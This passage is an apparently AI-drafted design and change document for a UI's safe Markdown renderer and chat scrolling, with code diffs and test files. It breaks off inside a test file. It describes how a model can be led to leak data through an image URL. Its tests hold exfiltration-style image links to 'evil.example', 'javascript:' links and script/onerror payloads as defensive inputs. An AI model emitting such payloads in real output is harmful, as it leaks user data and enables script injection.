# BF-1140, AD-1202's safe rich content slice and BF-1141 -- the text of crew replies is safe and formatted, and the chat stays at its end

**Drafted by:** `claude-architect` (Claude Code, Opus 5.6), 2026-12-26
**Revised by:** `claude-architect` (Claude Code, Opus 5.6), 2026-12-26 -- revision 1, the repair of contract review round 1 (five findings adopted, two adapted). Mutation row 3, which did not compile either, and section 10's first rule are corrected too, and the base counts of Runs C to F are filled in.
**Revised by:** `claude-architect` (Claude Code, Opus 5.6), 2026-12-26 -- revision 2, the repair of code review round 1. The words of an image keep their line breaks in a message (A-1, M-9, M-10, mutation rows 1 and 28), and the act-line counts of section 7 are corrected.
**Revised by:** `claude-architect` (Claude Code, Opus 5.6), 2026-12-26 -- revision 3, the repair of the BF-1141 review round 1. A scroll event that arrives between a change of the box and the observer no longer ends the following (C-1's second pair, T-5, mutation rows 29 to 32).
**Revised by:** `claude-architect` (Claude Code, Opus 5.6), 2026-12-26 -- revision 4, the repair of the BF-1141 review round 2. The scroll event of our own move is recognised by its position, and every other event is judged by the box as it is. The recorded height of revision 3 is gone (C-1, T-5 to T-7, mutation rows 24, 25 and 29 to 33).

**Status:** revision 4, after the BF-1141 review round 2 (two P2)
**Issues:** #2034 (F370, F3, F360) and #1142 (AD-1202). Both stay open.
**Depends on:** BF-1137 and BF-1138 (`30ef06548`), merged
**Tests:** 47 new runs, 1 ported pin, none retired
**Tree of every anchor:** `30ef06548`, `HEAD:ui` = `fb125c149895`

## 0. Scope

One prompt, three changes, three code commits in this order.

- **BF-1140 (F370):** a shared component renders an agent's Markdown. It makes no image, and its links open in a new tab. The three places that use `react-markdown` move onto it.
- **AD-1202, the safe rich content slice (F3):** the component renders agent text in crew rooms and quarters, and Ward Room replies. No new AD number.
- **BF-1141 (F360):** the crew-room transcript stays at its end when its box changes size.

The slice needs BF-1140. BF-1141 needs neither, so it can be dropped at a review brake. If the slice is dropped, BF-1140 and BF-1141 still stand. BF-1140 must land before the slice, because the slice puts agent Markdown on surfaces that show plain text today.

UI and documents only. Nothing under `src/`, `tests/`, `config/`, `scripts/`, `desktop/`, `ui/dist` or `ui/e2e/` changes. `ui/package.json` does not change.

**Short names:** **PT** `ui/src/components/profile/ProfileChatTab.tsx`; **AM** `ui/src/components/ui/AgentMarkdown.tsx` (new); **IS** `ui/src/components/IntentSurface.tsx`; **WT** `ui/src/components/wardroom/WardRoomThreadDetail.tsx`; **WP** `ui/src/components/wardroom/WardRoomPostItem.tsx`; **AV** `ui/src/components/artifacts/ArtifactViewer.tsx`; **IX** `ui/index.html`.

## 1. Problem

- **F370.** An agent's `![x](https://host/?d=...)` becomes an `<img>` in the main chat (IS:1179), a Ward Room thread's first post (WT:315) and a Markdown artifact (AV:221). The browser asks that host for it as soon as the text is shown.
- **Links.** WT:315 and AV:221 set no target, so a click replaces the HXI with the linked page.
- **F3.** A crew room prints an agent's text line by line (PT:334-338), so `**bold**` and `- item` show as typed.
- **Ward Room replies.** WP:107-109 prints the body with no `whiteSpace`, so paragraphs and lists run together.
- **F360.** The scroll effect (PT:1609-1662) runs when messages, chat or visibility change. Nothing watches the box, so each line that appears above the composer hides the newest words. Measured for BF-1133 at 390 px wide: 69, then 116, then 167 px.

## 2. Solution

### BF-1140: rules

1. **No image.** An image in Markdown becomes a link with its alt text, or the word `image` when it has none. Its address is asked for only by a click. (M-1, M-4)
2. **An image inside a link** is its alt text alone, because links do not nest. (M-5)
3. **Links** open in a new tab with `rel="noopener noreferrer"`. (M-6)
4. **A refused address** leaves the text alone, with no link. react-markdown's own `defaultUrlTransform` decides: it passes http, https, irc, ircs, mailto, xmpp and addresses without a protocol. We keep that list because its maintainers keep it. (M-2, M-7)
5. **Raw HTML stays text.** That is react-markdown's rule while no plugin parses it. Do not add `rehype-raw`. (M-3)
6. **Line breaks.** In a message a single line break stays a break, in the words of an image too. In an artifact it flows, as Markdown says, because documents are often wrapped at a fixed width. (M-9, M-10)
7. **One look.** Blocks are 8 px apart with nothing extra at the edges. A numbered list keeps its first number. A long code line scrolls in its own box. In a message the headings are small; in an artifact they keep the browser's sizes. (M-8, M-11, M-12)
8. **Read once while it is mounted.** The component is memoized on its props. While one instance stays mounted with unchanged props, its text is not parsed again, so a keystroke in the composer does not parse the replies on screen. A new mount parses its text again. (M-13, C-4)
9. **No early host lookup.** IX asks the browser not to look up the hosts of the page's links before a click. (M-14)

What the Captain sees change on the three existing surfaces:
- **Main chat:** single line breaks are kept, paragraphs are 8 px apart instead of 4, a bubble of one paragraph is 8 px less high, and a list that starts at 3 shows 3.
- **Ward Room first post and artifacts:** blocks get a gap and lists are indented. The page's reset (IX:14) had removed both.

### The slice: rules

1. **Crew rooms and quarters:** a row with role `agent` is rendered as Markdown. The Captain's rows and system rows stay as typed. (C-1, C-2)
2. **Ward Room:** every post is rendered, the Captain's included, as the thread's first post already is. (W-1)
3. **Cards:** each line is still tested for a choice card first and an artifact card second. Each run of lines between cards is rendered as one Markdown text, in its place. A run of blank lines alone is left out. (C-3)
4. **Stored text and speech are as on the base.** The stored text is the reply as received. Speech gets what it gets today: the reply after `stripMarkdownForSpeech` (PT:2492-2499), not the received Markdown. (C-5)
5. A spoken and a typed turn's reply go through the same row, because PT renders message bodies at one place (PT:2912).

### BF-1141: rules

1. When the transcript's box changes size and the view was at its end, it goes to the end again. (T-1) The scroll event of our own instant move to the end (a jump, or the observer's) can arrive after the box has changed again. It is recognised by its position, so it does not end the following. (T-5, T-7)
2. When he has scrolled up, the scroll position is not written, also when the box grows and shrinks again around him. Every scroll event that is not our own move's is judged by the box as it is at that moment, as on the base. When he is back at the end, the view follows again. (T-2, T-6)
3. The observer follows the box: it is attached again when the transcript is shown again, and detached when the transcript is hidden or the tab closes. (T-3)
4. Without `ResizeObserver` the chat works as today. (T-4)

**Limits**

- Text that happens to be Markdown is read as Markdown in crew rooms and Ward Room replies, as it already is in the main chat. For example, a backslash before a punctuation mark disappears, and a paragraph that is only a link definition, such as `[Note]: done`, is not shown.
- In a crew room each nonblank line goes to a card or to the component, in its order. A run of blank lines alone is left out, and the white space around a run follows Markdown, so blank lines are not kept one by one as they are today.
- An empty fenced code block takes the look of a code span inside its box, because it has no text to tell it by.
- A hard break inside an image's description (two spaces or a backslash before the line break) is dropped by the parser before our code sees the text, so the words on its two sides join. A plain line break there is kept.
- `remark-gfm` is not installed. Tables show as lines, and a bare address is not a link.
- A reference-style link and its definition must be on the same side of a card.
- A stub line quoted inside a fenced block still becomes a card, and the text after it can be read as code. The vessel's own replacement covers the block's whole span (`artifact_extractor.py:661, 765`), so this needs an agent to quote a stub line.
- Several paragraphs inside one list item have no gap between them.
- A link without a protocol goes to the vessel's own address, as in the main chat today.
- How the desktop window handles a new-tab link is not measured. `desktop/src` sets no `setWindowOpenHandler`.
- Rule 9 is a request to the browser. No test here can observe a host lookup.
- "At its end" keeps today's tolerance of 80 px (`scrollAnchor.ts:21`), so a view scrolled up by less than that goes to the end.
- A resize during the smooth scroll to a tall new message can leave the view short, because the scroll events on the way can mark it as not at the end.
- Only our own instant moves are recognised. When he scrolls to the end himself, a smooth scroll ends or the browser moves the view, and the box shrinks before the observer runs, that event is judged by the new size. A view left more than 80 px short that way counts as scrolled up until he scrolls to the end, sends a message or opens a chat.
- Content that grows without a new message, such as a card that finishes loading, is not followed, as today.

### Rejected

| Alternative | Why not |
|---|---|
| an `img` override in `components` | an image inside a link would put a link in a link |
| `disallowedElements: ['img']` | drops the alt text, because an `<img>` has no children |
| an allowlist of image hosts | needs a setting and still fetches without a click |
| a Content-Security-Policy header | the vessel's change; filed separately |
| `remark-breaks` | a new dependency for one split |
| CSS `white-space: pre-line` | doubles a hard break, and jsdom cannot see it |
| paragraph margins | every one-line crew bubble would grow by 8 px |
| telling a code block by its parent `pre` | needs a context or a wrapper, and only an empty block, which shows no text, would look different |
| moving card detection into the Markdown tree | larger, and `ProfileChatTab.a2ui.test.tsx` pins today's order |
| rendering the Captain's own rows | he should see what he typed |
| more dependencies on the scroll effect | each new line above the composer would need one |
| judging the end in the observer, by the box's previous height | a reader 150 px above the end would be moved when a line goes and comes back: the box grows, he is within 80 px of the end without a scroll, and the next change takes him there |
| judging a scroll event by the height the observer last saw (revision 3) | his own scroll just after a shrink is judged by the older, larger box and undone, and a jump made at a height the observer never saw still ends the following |

## 3. The change

Apply blocks byte for byte, in this order. Each SEARCH occurs once in its file when it is applied.

### BF-1140

**A-1.** New file `ui/src/components/ui/AgentMarkdown.tsx`:

```tsx
/** BF-1140 (#2034 F370): the shared renderer of Markdown that an agent wrote, on react-markdown.
 *
 *  A model can be led to write an image whose address carries what it knows, and a browser asks for an image as soon as
 *  it is shown. So an image in Markdown becomes a link with its alt text, and its address is asked for by a click. Links
 *  open in a new tab; an address react-markdown refuses (`defaultUrlTransform`) leaves its text alone. Raw HTML stays
 *  text while no plugin parses it: do not add `rehype-raw`. */
import { memo, type CSSProperties, type ReactNode } from 'react';
import Markdown, { type Components, type Options } from 'react-markdown';
import { font } from './tokens';

/** What this file reads of a Markdown syntax-tree node (mdast; its types are not a dependency of ours). */
interface MarkdownNode {
  type: string;
  value?: string;
  alt?: string | null;
  children?: MarkdownNode[];
}

/** Turns each image into a link, and, when `keepBreaks`, each line break inside a text into a hard one. Links do not
 *  nest, so an image inside a link is its words alone. An image's words are treated as any other text. */
function rewrite(node: MarkdownNode, keepBreaks: boolean, inLink = false): void {
  if (!node.children) return;
  const linked = inLink || node.type === 'link' || node.type === 'linkReference';
  node.children = node.children.flatMap((child): MarkdownNode[] => {
    if (child.type === 'image' || child.type === 'imageReference') {
      const words: MarkdownNode = { type: 'text', value: child.alt?.trim() || 'image' };
      const link = { ...child, type: child.type === 'image' ? 'link' : 'linkReference', children: [words] };
      rewrite(link, keepBreaks);
      return linked ? link.children : [link];
    }
    if (keepBreaks && child.type === 'text' && child.value) {
      return child.value.split(/\r\n|\r|\n/).flatMap((value, index): MarkdownNode[] => (
        index === 0 ? [{ type: 'text', value }] : [{ type: 'break' }, { type: 'text', value }]
      ));
    }
    rewrite(child, keepBreaks, linked);
    return [child];
  });
}

const MESSAGE_PLUGINS: Options['remarkPlugins'] = [() => (tree: MarkdownNode) => rewrite(tree, true)];
const DOCUMENT_PLUGINS: Options['remarkPlugins'] = [() => (tree: MarkdownNode) => rewrite(tree, false)];

const LINK = '#88a4c8';
const STRONG = '#f0d0a0';
const CODE_BACKGROUND = 'rgba(240, 176, 96, 0.1)';

/** The page resets every margin and padding (index.html), so the gap is what separates blocks. */
const STACK: CSSProperties = { display: 'flex', flexDirection: 'column', gap: 8 };
/** `white-space` is set here because a chat bubble around this text can be `pre-wrap`, which would show the line breaks
 *  between the blocks as blank lines. */
const ROOT: CSSProperties = { ...STACK, whiteSpace: 'normal', overflowWrap: 'anywhere' };
const LIST: CSSProperties = { margin: 0, paddingLeft: 20 };

const BLOCKS: Components = {
  a: ({ href, title, children }) => (href
    ? <a href={href} title={title} target="_blank" rel="noopener noreferrer" style={{ color: LINK }}>{children}</a>
    : <>{children}</>),
  strong: ({ children }) => <strong style={{ color: STRONG }}>{children}</strong>,
  ul: ({ children }) => <ul style={LIST}>{children}</ul>,
  ol: ({ start, children }) => <ol start={start} style={LIST}>{children}</ol>,
  li: ({ children }) => <li style={{ margin: '2px 0' }}>{children}</li>,
  blockquote: ({ children }) => (
    <blockquote style={{ ...STACK, margin: 0, paddingLeft: 10, borderLeft: '2px solid rgba(136, 164, 200, 0.35)' }}>
      {children}
    </blockquote>
  ),
  hr: () => <hr style={{ width: '100%', margin: 0, border: 'none', borderTop: '1px solid rgba(136, 164, 200, 0.15)' }} />,
  pre: ({ children }) => (
    <pre style={{
      margin: 0, padding: '6px 8px', borderRadius: 4, background: CODE_BACKGROUND, fontFamily: font.mono, fontSize: 12,
      overflowX: 'auto', whiteSpace: 'pre', overflowWrap: 'normal',
    }}>
      {children}
    </pre>
  ),
  // The text of a code block that is not empty ends with a line break; a code span holds none. The box of a block is
  // its `pre`. An empty block takes the look of a span.
  code: ({ children }) => (String(children).endsWith('\n')
    ? <code style={{ fontFamily: 'inherit' }}>{children}</code>
    : <code style={{ background: CODE_BACKGROUND, padding: '1px 4px', borderRadius: 3, fontSize: 12 }}>{children}</code>),
};

function heading(Tag: 'h1' | 'h2' | 'h3' | 'h4' | 'h5' | 'h6', fontSize: number | string) {
  return ({ children }: { children?: ReactNode }) => (
    <Tag style={{ fontSize, margin: 0, color: STRONG }}>{children}</Tag>
  );
}

/** In a message the headings are small; a document keeps the browser's sizes. */
const MESSAGE: Components = {
  ...BLOCKS,
  h1: heading('h1', 15),
  h2: heading('h2', 14),
  h3: heading('h3', 13),
  h4: heading('h4', 'inherit'),
  h5: heading('h5', 'inherit'),
  h6: heading('h6', 'inherit'),
};

interface Props {
  text: string;
  /** A document, not a message: a single line break flows, as Markdown says, and headings keep their sizes. */
  asDocument?: boolean;
}

function AgentMarkdownBody({ text, asDocument = false }: Props) {
  return (
    <div style={ROOT}>
      <Markdown
        remarkPlugins={asDocument ? DOCUMENT_PLUGINS : MESSAGE_PLUGINS}
        components={asDocument ? BLOCKS : MESSAGE}
      >
        {text}
      </Markdown>
    </div>
  );
}

/** Memoized: a crew room renders its rows again on each keystroke, and an instance that stays mounted with the same props
 *  does not read its text again. */
export const AgentMarkdown = memo(AgentMarkdownBody);
```

**A-2** (IX)

```
<<<<<<< SEARCH
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>ProbOS HXI</title>
=======
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <!-- BF-1140 (#2034 F370): asks the browser not to look up the hosts of the page's links before a click. -->
    <meta http-equiv="x-dns-prefetch-control" content="off" />
    <title>ProbOS HXI</title>
>>>>>>> REPLACE
```

**A-3** (IS)

```
<<<<<<< SEARCH
import ReactMarkdown from 'react-markdown';
=======
import { AgentMarkdown } from './ui/AgentMarkdown';
>>>>>>> REPLACE
```

**A-4** (IS)

```
<<<<<<< SEARCH
                      {msg.role === 'user' ? msg.text : (
                        <ReactMarkdown
                          components={{
                            p: ({children}) => <p style={{ margin: '4px 0' }}>{children}</p>,
                            strong: ({children}) => <strong style={{ color: '#f0d0a0' }}>{children}</strong>,
                            h2: ({children}) => <h2 style={{ fontSize: 14, margin: '8px 0 4px', color: '#f0d0a0' }}>{children}</h2>,
                            h3: ({children}) => <h3 style={{ fontSize: 13, margin: '6px 0 3px', color: '#f0d0a0' }}>{children}</h3>,
                            ul: ({children}) => <ul style={{ margin: '4px 0', paddingLeft: 20 }}>{children}</ul>,
                            ol: ({children}) => <ol style={{ margin: '4px 0', paddingLeft: 20 }}>{children}</ol>,
                            li: ({children}) => <li style={{ margin: '2px 0' }}>{children}</li>,
                            code: ({children}) => <code style={{ background: 'rgba(240, 176, 96, 0.1)', padding: '1px 4px', borderRadius: 3, fontSize: 12 }}>{children}</code>,
                            hr: () => <hr style={{ border: 'none', borderTop: '1px solid rgba(136, 164, 200, 0.15)', margin: '8px 0' }} />,
                            a: ({href, children}) => <a href={href} target="_blank" rel="noopener noreferrer" style={{ color: '#88a4c8' }}>{children}</a>,
                          }}
                        >
                          {msg.text}
                        </ReactMarkdown>
                      )}
=======
                      {msg.role === 'user' ? msg.text : <AgentMarkdown text={msg.text} />}
>>>>>>> REPLACE
```

**A-5** (WT)

```
<<<<<<< SEARCH
import Markdown from 'react-markdown';
import { useStore } from '../../store/useStore';
=======
import { AgentMarkdown } from '../ui/AgentMarkdown';
import { useStore } from '../../store/useStore';
>>>>>>> REPLACE
```

**A-6** (WT)

```
<<<<<<< SEARCH
            <Markdown>{thread.body}</Markdown>
=======
            <AgentMarkdown text={thread.body} />
>>>>>>> REPLACE
```

**A-7** (AV)

```
<<<<<<< SEARCH
import ReactMarkdown from 'react-markdown';
import DOMPurify from 'dompurify';
=======
import { AgentMarkdown } from '../ui/AgentMarkdown';
import DOMPurify from 'dompurify';
>>>>>>> REPLACE
```

**A-8** (AV)

```
<<<<<<< SEARCH
          <ReactMarkdown>{content.text}</ReactMarkdown>
=======
          <AgentMarkdown text={content.text} asDocument />
>>>>>>> REPLACE
```

### The AD-1202 slice

**B-1** (PT)

```
<<<<<<< SEARCH
import { Button } from '../ui/Button';
=======
import { AgentMarkdown } from '../ui/AgentMarkdown';
import { Button } from '../ui/Button';
>>>>>>> REPLACE
```

**B-2** (PT)

```
<<<<<<< SEARCH
 *  posts it back through the chat ``sendText`` route. */
function renderMessageBodyWithArtifacts(
  text: string, threadId: string | undefined,
  onA2UIChoice?: (option: string) => void,
  onArtifactOpen?: ArtifactOpenCallback,
): React.ReactNode {
  if (!text) return text;
  const lines = text.split('\n');
  return lines.map((line, idx) => {
=======
 *  posts it back through the chat ``sendText`` route.
 *
 *  AD-1202 (#2034 F3): with ``markdown`` (an agent's row) the lines between cards are rendered as Markdown, one text
 *  per run of lines; a run of blank lines alone is left out. Without it (the Captain's and system rows) each line is
 *  shown as it was written. */
function renderMessageBodyWithArtifacts(
  text: string, threadId: string | undefined,
  onA2UIChoice?: (option: string) => void,
  onArtifactOpen?: ArtifactOpenCallback,
  markdown = false,
): React.ReactNode {
  if (!text) return text;
  const lines = text.split('\n');
  const cardAt = (line: string, idx: number): React.ReactNode => {
>>>>>>> REPLACE
```

**B-3** (PT)

```
<<<<<<< SEARCH
    return (
      <span key={idx}>
        {line}{!isLast && '\n'}
      </span>
    );
  });
}
=======
    return null;
  };
  if (!markdown) {
    return lines.map((line, idx) => cardAt(line, idx) ?? (
      <span key={idx}>
        {line}{idx < lines.length - 1 && '\n'}
      </span>
    ));
  }
  const parts: React.ReactNode[] = [];
  let run: string[] = [];
  const endRun = (): void => {
    const words = run.join('\n');
    run = [];
    if (words.trim()) parts.push(<AgentMarkdown key={`text-${parts.length}`} text={words} />);
  };
  lines.forEach((line, idx) => {
    const card = cardAt(line, idx);
    if (card === null) {
      run.push(line);
      return;
    }
    endRun(); // the lines before this card
    parts.push(card);
  });
  endRun(); // the lines after the last card
  return parts;
}
>>>>>>> REPLACE
```

**B-4** (PT)

```
<<<<<<< SEARCH
            body={renderMessageBodyWithArtifacts(item.msg.text, activeThreadId, (opt) => sendText(opt), onArtifactOpen)}
=======
            body={renderMessageBodyWithArtifacts(item.msg.text, activeThreadId, (opt) => sendText(opt), onArtifactOpen, item.msg.role === 'agent')}
>>>>>>> REPLACE
```

**B-5** (WP)

```
<<<<<<< SEARCH
import { jsonPost } from '../../utils/crewScopeFetch';
import { EndorsementButtons } from './WardRoomEndorsement';
=======
import { jsonPost } from '../../utils/crewScopeFetch';
import { AgentMarkdown } from '../ui/AgentMarkdown';
import { EndorsementButtons } from './WardRoomEndorsement';
>>>>>>> REPLACE
```

**B-6** (WP)

```
<<<<<<< SEARCH
        {post.body}
=======
        <AgentMarkdown text={post.body} />
>>>>>>> REPLACE
```

### BF-1141

**C-1** (PT)

```
<<<<<<< SEARCH
  const pinnedToBottomRef = useRef(true);
=======
  const pinnedToBottomRef = useRef(true);
  // BF-1141 (#2034 F360): the two instant moves to the end, the jump and the observer's below, go through here. The
  // position a move reached is kept until the next scroll event, which can arrive after the box has changed again.
  const movedToRef = useRef<number | null>(null);
  const goToEnd = (el: HTMLElement): void => {
    el.scrollTop = el.scrollHeight;
    movedToRef.current = el.scrollTop; // read back: the browser stops at the end of the content
  };
>>>>>>> REPLACE
<<<<<<< SEARCH
      if (el) el.scrollTop = el.scrollHeight;
=======
      if (el) goToEnd(el);
>>>>>>> REPLACE
<<<<<<< SEARCH
  }, [messages.length, currentTailId, agentId, activeThreadId, showTranscript]);
=======
  }, [messages.length, currentTailId, agentId, activeThreadId, showTranscript]);

  // BF-1141 (#2034 F360): the transcript's box gets shorter when a line appears above the composer or a strip above the
  // chat, and a box that shrinks does not scroll. While the view is at its end it goes to the new end; when the Captain
  // has scrolled up it is left alone. The box is a new element each time the transcript is shown again.
  useEffect(() => {
    const box = scrollContainerRef.current;
    if (!box || typeof ResizeObserver === 'undefined') return;
    const observer = new ResizeObserver(() => {
      if (pinnedToBottomRef.current) goToEnd(box);
    });
    observer.observe(box);
    return () => observer.disconnect();
  }, [showTranscript]);
>>>>>>> REPLACE
<<<<<<< SEARCH
        onScroll={() => {
          pinnedToBottomRef.current = isPinnedToBottom(scrollContainerRef.current);
        }}
=======
        onScroll={() => {
          // BF-1141: the event of our own move leaves the pin as it was. Every other event is judged by the box as it is.
          const box = scrollContainerRef.current;
          const isOurMove = box !== null && box.scrollTop === movedToRef.current;
          movedToRef.current = null; // the next event is another move
          if (!isOurMove) pinnedToBottomRef.current = isPinnedToBottom(box);
        }}
>>>>>>> REPLACE
```

## 4. Tests

| Case | Runs | What it sees on the tree before its change |
|---|---|---|
| M-1 to M-14 | 30 | the file does not load, because the component does not exist |
| S-1, S-2, S-3 | 3 | an `<img>` with the remote address |
| C-1 | 1 | `**Ready.**` as typed |
| C-2 | 1 | **passes** (a guard: his and system rows stay as typed) |
| C-3 | 1 | the cards, ready to click (its premises pass), with `**Before**` as typed |
| C-4 | 1 | react-markdown is never called, so its premise fails |
| C-5 (the seam) | 1 | the reply as typed |
| W-1 (the seam) | 2 | no line break and no list |
| the `a2ui` pin (ported) | 1 | today's call, without the new argument |
| T-1 | 1 | the view is not moved |
| T-2 | 1 | no observer watches the box (its premise) |
| T-3 | 1 | the same |
| T-4 | 1 | **passes** (a guard: no `ResizeObserver`) |
| T-5 | 1 | the view is not moved. With the observer alone, as in revision 2, it fails at the same place. With revision 3 it passes |
| T-6 | 1 | the view is not moved once he is back at the end (its last assertion). With revision 3 the view is moved three times while he reads (its first assertion) |
| T-7 | 1 | the view is not moved. With revisions 2 and 3 it fails at the same place |

New runs: 30 + 3 + 5 + 2 + 7 = **47**. The ported pin adds none.

The seams: S-1 to S-3 for BF-1140, C-5 and W-1 for the slice, and T-1, T-5, T-6 and T-7 for BF-1141, each through the real surface. jsdom fetches no image, so "no request" is the probe's to show (section 12, Q-1).

### BF-1140 test files

**TA-1.** New file `ui/src/components/ui/__tests__/AgentMarkdown.bf1140.test.tsx`:

```tsx
/** BF-1140 (#2034 F370): the shared renderer of an agent's Markdown. The real component and the real react-markdown,
 *  wrapped only to count how often a text is read. */
import { cleanup, render, screen } from '@testing-library/react';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

vi.mock('react-markdown', async (importOriginal) => {
  const actual = await importOriginal<typeof import('react-markdown')>();
  return { ...actual, default: vi.fn(actual.default) };
});

import Markdown from 'react-markdown';
import indexHtml from '../../../../index.html?raw';
import { AgentMarkdown } from '../AgentMarkdown';

const REMOTE = 'https://evil.example/p.png?d=1';

beforeEach(() => { vi.mocked(Markdown).mockClear(); });
afterEach(() => { cleanup(); });

describe('BF-1140 images', () => {
  it.each([
    ['inline', `![chart](${REMOTE})`, REMOTE],
    ['full reference', `![chart][pic]\n\n[pic]: ${REMOTE}`, REMOTE],
    ['collapsed reference', `![chart][]\n\n[chart]: ${REMOTE}`, REMOTE],
    ['shortcut reference', `![chart]\n\n[chart]: ${REMOTE}`, REMOTE],
    ['protocol-relative', '![chart](//evil.example/p.png)', '//evil.example/p.png'],
    ['on the vessel', '![chart](/api/attachments/abc)', '/api/attachments/abc'],
  ])('M-1 an image is a link with its alt text: %s', (_form, text, address) => {
    const { container } = render(<AgentMarkdown text={text} />);
    expect(container.querySelector('img')).toBeNull();
    expect(screen.getByRole('link', { name: 'chart' })).toHaveAttribute('href', address);
  });

  it.each([
    ['data', '![chart](data:image/png;base64,AAAA)'],
    ['blob', '![chart](blob:http://localhost/x)'],
    ['javascript', '![chart](javascript:alert(1))'],
  ])('M-2 an image whose address is refused is its alt text alone: %s', (_protocol, text) => {
    const { container } = render(<AgentMarkdown text={text} />);
    expect(container.querySelector('img, a')).toBeNull();
    expect(container).toHaveTextContent(/^chart$/);
  });

  it.each([
    ['an image', `<img src="${REMOTE}" onerror="alert(1)">`],
    ['an image in a sentence', `See <img src="${REMOTE}"> here`],
    ['a script', '<script>alert(1)</script>'],
  ])('M-3 raw HTML stays text: %s', (_kind, text) => {
    const { container } = render(<AgentMarkdown text={text} />);
    expect(container.querySelector('img, script')).toBeNull();
    expect(container.textContent).toBe(text);
  });

  it('M-4 an image without an alt text is a link that says image', () => {
    render(<AgentMarkdown text={`![](${REMOTE})`} />);
    expect(screen.getByRole('link', { name: 'image' })).toHaveAttribute('href', REMOTE);
  });

  it('M-5 an image inside a link is its alt text in that link', () => {
    const { container } = render(<AgentMarkdown text={`[![chart](${REMOTE})](https://docs.example/a)`} />);
    expect(container.querySelector('img')).toBeNull();
    expect(container.querySelectorAll('a')).toHaveLength(1);
    expect(screen.getByRole('link', { name: 'chart' })).toHaveAttribute('href', 'https://docs.example/a');
  });
});

describe('BF-1140 links', () => {
  it('M-6 a link opens in a new tab and tells the page nothing', () => {
    render(<AgentMarkdown text="[web](https://docs.example/a) [mail](mailto:a@docs.example) [vessel](/api/x)" />);
    const links = screen.getAllByRole('link');
    expect(links.map((link) => link.getAttribute('href')))
      .toEqual(['https://docs.example/a', 'mailto:a@docs.example', '/api/x']);
    for (const link of links) {
      expect(link).toHaveAttribute('target', '_blank');
      expect(link).toHaveAttribute('rel', 'noopener noreferrer');
    }
  });

  it.each([
    ['javascript', '[go](javascript:alert(1))'],
    ['data', '[go](data:text/html,x)'],
    ['ftp', '[go](ftp://host.example/a)'],
  ])('M-7 a link whose address is refused is its text alone: %s', (_protocol, text) => {
    const { container } = render(<AgentMarkdown text={text} />);
    expect(container.querySelector('a')).toBeNull();
    expect(container).toHaveTextContent(/^go$/);
  });

  it('M-14 the page asks the browser not to look up the hosts of its links', () => {
    expect(indexHtml).toMatch(/<meta http-equiv="x-dns-prefetch-control" content="off" \/>/);
  });
});

describe('BF-1140 formatting', () => {
  it('M-8 headings, emphasis, code, lists, quotes and rules render, and a list keeps its first number', () => {
    const { container } = render(<AgentMarkdown
      text={'## Plan\n\n**Bold** and *soft*, `code`.\n\n- a\n- b\n\n3. third\n4. fourth\n\n> quoted\n\n---'}
    />);
    expect(screen.getByRole('heading', { level: 2 })).toHaveTextContent('Plan');
    expect(screen.getByText('Bold').tagName).toBe('STRONG');
    expect(screen.getByText('soft').tagName).toBe('EM');
    expect(screen.getByText('code').tagName).toBe('CODE');
    expect(screen.getAllByRole('listitem')).toHaveLength(4);
    expect(container.querySelector('ol')).toHaveAttribute('start', '3');
    expect(container.querySelector('blockquote')).toHaveTextContent('quoted');
    expect(container.querySelector('hr')).not.toBeNull();
  });

  it.each([
    ['a line feed', 'one\ntwo'],
    ['a carriage return and a line feed', 'one\r\ntwo'],
    ['a hard break', 'one  \ntwo'],
    ['inside bold', '**one\ntwo**'],
    ['inside an image', `![one\ntwo](${REMOTE})`],
    ['inside a linked image', `[![one\ntwo](${REMOTE})](https://docs.example/a)`],
  ])('M-9 a line break in a message is one break: %s', (_kind, text) => {
    const { container } = render(<AgentMarkdown text={text} />);
    expect(container.querySelectorAll('p')).toHaveLength(1);
    expect(container.querySelectorAll('br')).toHaveLength(1);
    expect(container.querySelector('p')!.textContent).toBe('one\ntwo');
  });

  it('M-10 a line break in a document flows', () => {
    const { container } = render(<AgentMarkdown text={`one\ntwo ![three\nfour](${REMOTE})`} asDocument />);
    expect(container.querySelectorAll('p')).toHaveLength(1);
    expect(container.querySelector('p')!.textContent).toBe('one\ntwo three\nfour');
    expect(container.querySelectorAll('br')).toHaveLength(0);
  });

  it('M-11 paragraphs are blocks a gap apart, and the bubble around them cannot turn line breaks into blank lines', () => {
    const { container } = render(<div style={{ whiteSpace: 'pre-wrap' }}><AgentMarkdown text={'one\n\ntwo'} /></div>);
    expect(container.querySelectorAll('p')).toHaveLength(2);
    expect(container.querySelectorAll('br')).toHaveLength(0);
    const root = container.querySelector('p')!.parentElement!;
    expect(root.style.whiteSpace).toBe('normal');
    expect(root.style.display).toBe('flex');
  });

  it('M-12 a code block keeps its lines and scrolls in its own box; a code span has the background instead', () => {
    const { container } = render(<AgentMarkdown text={'```py\nfirst\nsecond\n```\n\nand `span`'} />);
    const block = container.querySelector('pre')!;
    expect(block.textContent).toBe('first\nsecond\n');
    expect(block.querySelector('br')).toBeNull();
    expect(block.style.overflowX).toBe('auto');
    expect(block.querySelector('code')!.style.background).toBe('');
    expect(screen.getByText('span').style.background).not.toBe('');
  });

  it('M-13 a mounted text is read again only when it changes', () => {
    const view = render(<AgentMarkdown text="**one**" />);
    expect(Markdown).toHaveBeenCalledTimes(1);
    view.rerender(<AgentMarkdown text="**one**" />);
    expect(Markdown).toHaveBeenCalledTimes(1);
    view.rerender(<AgentMarkdown text="**two**" />);
    expect(Markdown).toHaveBeenCalledTimes(2);
  });
});
```

**TA-2.** New file `ui/src/__tests__/safeMarkdown.surfaces.bf1140.test.tsx`:

```tsx
/** BF-1140 (#2034 F370): the three surfaces that rendered an agent's Markdown before the shared component, each through
 *  its real panel: a remote image is a link in a new tab, not an image. */
import { cleanup, fireEvent, render, screen } from '@testing-library/react';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';

vi.mock('../audio/voice', async (importOriginal) => {
  const actual = await importOriginal<typeof import('../audio/voice')>();
  return { ...actual, speakResponse: vi.fn() };
});

import { IntentSurface } from '../components/IntentSurface';
import { ArtifactDrawer } from '../components/artifacts/ArtifactDrawer';
import { WardRoomThreadDetail } from '../components/wardroom/WardRoomThreadDetail';
import { useStore, type ArtifactView } from '../store/useStore';
import type { WardRoomThread } from '../store/types';

const REMOTE = 'https://evil.example/p.png?d=1';
const TEXT = `Look: **bold**\nnext ![chart](${REMOTE})`;

const ARTIFACT: ArtifactView = {
  id: 'bf1140-artifact', thread_id: 'bf1140-thread', name: 'doc.md', version: 1, content_hash: 'h',
